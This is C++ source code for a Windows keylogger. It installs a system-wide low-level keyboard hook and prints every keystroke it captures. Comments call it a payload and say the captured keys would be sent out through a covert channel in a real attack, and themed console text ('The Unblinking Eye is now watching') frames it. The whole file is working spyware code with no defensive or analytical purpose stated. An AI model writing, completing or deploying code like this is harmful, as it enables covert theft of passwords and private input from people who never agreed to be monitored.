#include <iostream>
#include <windows.h>
#include <string>

// A handle for our keylogger thread
HHOOK g_hKeyboardHook;

// A simple function to log the key to the console, but this would be
// where you'd send it through the whispering channel
void logKeystroke(DWORD vkCode) {
    char key[16];
    DWORD keyChar = 0;
    if (vkCode >= 'A' && vkCode <= 'Z') {
        keyChar = MapVirtualKey(vkCode, MAPVK_VK_TO_CHAR);
    } else {
        // Special keys, we just use their codes for this example
        // In a real payload, you would handle these properly
        keyChar = vkCode;
    }
    printf("%c", keyChar);
}

// Our hook procedure, the function that gets called every time a key is pressed
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        PKBDLLHOOKSTRUCT p = (PKBDLLHOOKSTRUCT)lParam;
        if (wParam == WM_KEYDOWN) {
            logKeystroke(p->vkCode);
        }
    }
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}

int main() {
    // The keylogger must live in its own thread to not block the main process
    // For our purposes, we just run it in the main thread for simplicity
    std::cout << "The Unblinking Eye is now watching... (Press 'Q' to exit)" << std::endl;

    // Set the hook
    g_hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0) && msg.message != WM_QUIT) {
        if (GetAsyncKeyState('Q') & 0x8000) {
            PostQuitMessage(0);
        }
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    // The ritual is over, release the hook
    UnhookWindowsHookEx(g_hKeyboardHook);
    return 0;
}
